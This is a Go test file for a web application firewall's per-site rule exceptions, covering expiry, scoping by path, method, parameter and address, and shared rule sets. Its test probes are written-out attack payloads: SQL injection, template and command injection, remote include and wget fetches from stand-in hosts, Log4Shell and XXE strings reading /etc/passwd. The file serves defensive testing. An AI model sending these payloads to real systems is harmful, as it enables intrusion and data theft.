package main

import (
	"encoding/json"
	"fmt"
	"io"
	"maps"
	"net/http"
	"net/http/httptest"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/corazawaf/coraza/v3"
)

// exceptionLab serves a site with exceptions as they stand in a site file.
func exceptionLab(t *testing.T, o origin, exceptions string) *originLab {
	t.Helper()
	lab := startOriginLab(t, site{Domain: "ex.test", Origins: []origin{o}})
	at, err := json.Marshal(o)
	if err != nil {
		t.Fatal(err)
	}
	lab.writeSites(`[{"domain":"ex.test","mode":"block","policy":"basic","origins":[` + string(at) + `],"rule_exceptions":` + exceptions + `}]`)
	lab.e.load(false)
	return lab
}

// At policy basic only rule 10145 refuses this payload.
const templateAttack = "%7B%7B7*7%7D%7D"

// consui3, conssites17: a passed end date; consui16: the scope counts.
func TestRuleExceptions(t *testing.T) {
	o := testOrigin(t, answer("ok"))
	now := time.Now().UTC()
	hour := func(h int) string { return now.Add(time.Duration(h) * time.Hour).Format(time.RFC3339) }
	yesterday, today := now.AddDate(0, 0, -1).Format(time.DateOnly), now.Format(time.DateOnly)
	for name, c := range map[string]struct {
		exceptions, method, target string
		passes                     bool
	}{
		"none":                 {`[]`, "GET", "/a?q=" + templateAttack, false},
		"number":               {`[10145]`, "GET", "/a?q=" + templateAttack, true},
		"old, path is a note":  {`[{"rule_id":10145,"path":"/b"}]`, "GET", "/a?q=" + templateAttack, true},
		"old, expired":         {`[{"rule_id":10145,"expires_at":"` + hour(-1) + `"}]`, "GET", "/a?q=" + templateAttack, false},
		"old, not yet expired": {`[{"rule_id":10145,"expires_at":"` + hour(1) + `"}]`, "GET", "/a?q=" + templateAttack, true},
		"last day":             {`[{"rule_id":10145,"expires_at":"` + today + `"}]`, "GET", "/a?q=" + templateAttack, true},
		"day passed":           {`[{"rule_id":10145,"expires_at":"` + yesterday + `"}]`, "GET", "/a?q=" + templateAttack, false},
		"unreadable date":      {`[{"rule_id":10145,"expires_at":"besok"}]`, "GET", "/a?q=" + templateAttack, false},
		"disabled":             {`[{"rule_id":10145,"enabled":false}]`, "GET", "/a?q=" + templateAttack, false},
		"another rule":         {`[942100]`, "GET", "/a?q=" + templateAttack, false},

		"scoped, everything":    {`[{"rule_id":10145,"scoped":true}]`, "GET", "/a?q=" + templateAttack, true},
		"scoped, expired":       {`[{"rule_id":10145,"scoped":true,"expires_at":"` + hour(-1) + `"}]`, "GET", "/a?q=" + templateAttack, false},
		"path":                  {`[{"rule_id":10145,"scoped":true,"path":"/a"}]`, "GET", "/a?q=" + templateAttack, true},
		"other path":            {`[{"rule_id":10145,"scoped":true,"path":"/a"}]`, "GET", "/a/b?q=" + templateAttack, false},
		"prefix":                {`[{"rule_id":10145,"scoped":true,"path":"/a/","path_match":"prefix"}]`, "GET", "/a/b?q=" + templateAttack, true},
		"prefix left again":     {`[{"rule_id":10145,"scoped":true,"path":"/a/","path_match":"prefix"}]`, "GET", "/a/../b?q=" + templateAttack, false},
		"prefix left, encoded":  {`[{"rule_id":10145,"scoped":true,"path":"/a/","path_match":"prefix"}]`, "GET", "/a/%2e%2e/b?q=" + templateAttack, false},
		"method":                {`[{"rule_id":10145,"scoped":true,"method":"get"}]`, "GET", "/a?q=" + templateAttack, true},
		"other method":          {`[{"rule_id":10145,"scoped":true,"method":"POST"}]`, "GET", "/a?q=" + templateAttack, false},
		"parameter":             {`[{"rule_id":10145,"scoped":true,"param":"ARGS:q"}]`, "GET", "/a?q=" + templateAttack, true},
		"other parameter":       {`[{"rule_id":10145,"scoped":true,"param":"ARGS:q"}]`, "GET", "/a?q=1&p=" + templateAttack, false},
		"both parameters":       {`[{"rule_id":10145,"scoped":true,"param":"ARGS:q"}]`, "GET", "/a?q=" + templateAttack + "&p=" + templateAttack, false},
		"address":               {`[{"rule_id":10145,"scoped":true,"source_ip":"127.0.0.0/8"}]`, "GET", "/a?q=" + templateAttack, true},
		"other address":         {`[{"rule_id":10145,"scoped":true,"source_ip":"203.0.113.9"}]`, "GET", "/a?q=" + templateAttack, false},
		"address is no address": {`[{"rule_id":10145,"scoped":true,"source_ip":"kantor"}]`, "GET", "/a?q=" + templateAttack, false},
		"two of one rule":       {`[{"rule_id":10145,"scoped":true,"path":"/b"},{"rule_id":10145,"scoped":true,"path":"/a"}]`, "GET", "/a?q=" + templateAttack, true},
	} {
		status, _, _ := exceptionLab(t, o, c.exceptions).do(c.method, "ex.test", c.target, nil)
		if (status == http.StatusOK) != c.passes {
			t.Errorf("%s: %d, passes = %v", name, status, c.passes)
		}
	}
}

func TestExceptionEndsWithoutANewFile(t *testing.T) {
	end := time.Now().Add(3 * time.Second).UTC().Format(time.RFC3339Nano)
	lab := exceptionLab(t, testOrigin(t, answer("ok")), `[{"rule_id":10145,"expires_at":"`+end+`"}]`)
	if got := lab.get("ex.test", "/?q="+templateAttack); got != http.StatusOK {
		t.Fatalf("before the end: %d", got)
	}
	for end := time.Now().Add(15 * time.Second); time.Now().Before(end); time.Sleep(50 * time.Millisecond) {
		if lab.get("ex.test", "/?q="+templateAttack) == http.StatusForbidden {
			return
		}
	}
	t.Fatal("the exception still counts after its end")
}

// Exceptions are no reason to compile the rules again: each set of them needs several
// megabytes, and 200 sites with exceptions of their own did not fit into 1 GiB.
func TestSitesWithExceptionsShareTheRules(t *testing.T) {
	origins := []origin{testOrigin(t, answer("ok"))}
	var entries []siteEntry
	for i := range 200 {
		s := site{Domain: fmt.Sprintf("s%d.test", i), Mode: "block", Policy: "basic", Origins: origins, RuleExceptions: []ruleException{{RuleID: 942100 + 10*i}, {RuleID: 10145}}}
		if i == 0 {
			s.RuleExceptions = nil
		}
		entries = append(entries, siteEntry{site: s})
	}
	rt := newRouterBuilder("basic", "", nil).build(&router{}, entries)
	if rt.count != 200 || rt.wafCount != 1 {
		t.Fatalf("%d sites with %d sets of rules, want 200 with 1: %+v", rt.count, rt.wafCount, rt.problems)
	}
	for i, blocked := range []bool{true, false} {
		r := httptest.NewRequest("GET", "/?q="+templateAttack, nil)
		if res := rt.handlers[i].inspect(okOrigin(), httptest.NewRecorder(), r, "shared"); res.Blocked != blocked {
			t.Errorf("site %d: %+v, blocked = %v", i, res, blocked)
		}
	}
	for _, sh := range rt.handlers {
		sh.release()
	}
}

// everyRule are requests that together set off rules of every kind: of both phases, of
// several parts, our own, and those that add up the score.
var everyRule = []crsProbe{
	{"GET", "/?id=1'+OR+'1'%3D'1'--+-&q=" + templateAttack, "", ""},
	{"GET", "/?q=%3Bid%3B+cat+/etc/passwd&page=https://evil.example/shell.txt", "", ""},
	{"GET", "/?a=1&a=2&q=/*!50000select*/+1+--+x&b=%2525", "", ""},
	{"PURGE", "/.env?x=%00", "", ""},
	{"GET", "/a/../../etc/passwd?f=php://input", "", ""},
	{"POST", "/siswa", formType, "nama=%3Cscript%3Ealert(1)%3C/script%3E&password=%27+OR+1%3D1--+-&x=phpinfo()"},
	{"POST", "/siswa", jsonType, `{"q":"${jndi:ldap://a.example/x}","r":"java.lang.Runtime unmarshaller","s":"$(wget http://198.51.100.7/a)","t":"union select 1 from users"}`},
	{"POST", "/siswa", jsonType, `{"q": rusak`},
	{"POST", "/siswa", "application/x-java", "a"},
	{"POST", "/siswa", "application/xml", `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`},
}

// An exception must have the same effect as when the rule was taken out of the text.
func TestExceptionsLikeRulesThatAreGone(t *testing.T) {
	send := func(waf coraza.WAF, s site, p crsProbe) (string, []int) {
		r := httptest.NewRequest(p.method, p.target, strings.NewReader(p.body))
		r.Header.Set("Content-Type", p.contentType)
		r.Header.Set("Content-Length", strconv.Itoa(len(p.body)))
		r.Header.Set("User-Agent", "sqlmap/1.8")
		r.Header.Set("Referer", "https://a.test/?q=;id;")
		in := &inspection{waf: waf, r: r, exceptions: compileExceptions(s, ignoreReport).forRequest(r)}
		tx := in.newTransaction()
		defer endTransaction(tx)
		if in.readHeaders(tx) == nil {
			if err := in.readBody(tx); err != nil {
				t.Fatal(err)
			}
		}
		if tx.Interruption() == nil {
			tx.ProcessResponseHeaders(500, "HTTP/1.1")
			_, _ = tx.ProcessResponseBody()
		}
		var out []string
		var ids []int
		for _, m := range tx.MatchedRules() {
			ids = append(ids, m.Rule().ID())
			for _, d := range m.MatchedDatas() {
				out = append(out, fmt.Sprintf("%d %s:%s", m.Rule().ID(), d.Variable().Name(), d.Key()))
			}
		}
		slices.Sort(out)
		return fmt.Sprintf("%+v\n%s", tx.Interruption(), strings.Join(out, "\n")), ids
	}
	for _, c := range []struct{ policy, mode string }{{"strict", "monitor"}, {"standard", "block"}} {
		plain := site{Domain: "a.test", Mode: c.mode, Policy: c.policy}
		directives := siteWAFDirectives(plain, "standard", "")
		shared, err := compileSiteWAF(directives)
		if err != nil {
			t.Fatal(err)
		}
		found := map[int]bool{920220: true, 932236: true, 932235: true, 949110: true, 931130: true, 123: true} // also rules that are replaced or gone
		for _, p := range everyRule {
			_, ids := send(shared, plain, p)
			for _, id := range ids {
				found[id] = true
			}
		}
		if len(found) < 40 {
			t.Fatalf("only %d rules set off", len(found))
		}
		all := slices.Sorted(maps.Keys(found))
		sets := [][]int{all, all[:len(all)/2], all[len(all)/2:]}
		for i := 0; i < len(all); i += 8 { // the rules of one set must not hide each other
			set := []int{all[i]}
			if i+1 < len(all) {
				set = append(set, all[len(all)-1-i/2])
			}
			sets = append(sets, set)
		}
		for _, set := range sets {
			s, text := plain, directives
			for _, id := range set {
				s.RuleExceptions = append(s.RuleExceptions, ruleException{RuleID: id})
				text += "\nSecRuleRemoveById " + strconv.Itoa(currentRuleID(id))
			}
			own, err := compileSiteWAF(text)
			if err != nil {
				t.Fatal(err)
			}
			for _, p := range everyRule {
				want, _ := send(own, plain, p)
				if got, _ := send(shared, s, p); got != want {
					t.Errorf("%s, exceptions %v, %s %s %s\nrules gone:\n%s\nexceptions:\n%s", c.policy, set, p.method, p.target, p.body, want, got)
				}
			}
			_ = own.(*siteWAF).Close()
		}
	}
}

// Every later part of a body has a transaction of its own, for which an exception counts too.
func TestExceptionInLaterParts(t *testing.T) {
	filler := strings.Repeat("a", 1<<20)
	body := `{"satu":"` + filler + `","dua":"` + filler + `","tiga":"{{7*7}}"}`
	for exceptions, want := range map[string]int{`[]`: http.StatusForbidden, `[{"rule_id":10145}]`: http.StatusOK} {
		lab := exceptionLab(t, testOrigin(t, func(w http.ResponseWriter, r *http.Request) {
			if _, err := io.Copy(io.Discard, r.Body); err != nil {
				panic(http.ErrAbortHandler)
			}
		}), exceptions)
		if status, _, _ := lab.do("POST", "ex.test", "/", strings.NewReader(body), "Content-Type", jsonType); status != want {
			t.Errorf("%s: %d, want %d", exceptions, status, want)
		}
	}
}

func TestExceptionReports(t *testing.T) {
	var s site
	err := json.Unmarshal([]byte(`{"rule_exceptions":[123, 942100, {"rule_id":10145,"expires_at":"besok"}, {"rule_id":932236,"scoped":true,"param":"NOTHING:x"}, {"rule_id":10000040}, {"path":"/"}]}`), &s)
	if err != nil {
		t.Fatal(err)
	}
	var got []string
	compileExceptions(s, func(_, message string) { got = append(got, message) })
	all := strings.Join(got, "\n")
	if len(got) != 4 || !strings.Contains(all, "no rule 123") || !strings.Contains(all, "besok") || !strings.Contains(all, "NOTHING:x") || !strings.Contains(all, "without a rule number") {
		t.Errorf("%d reports:\n%s", len(got), all)
	}
}
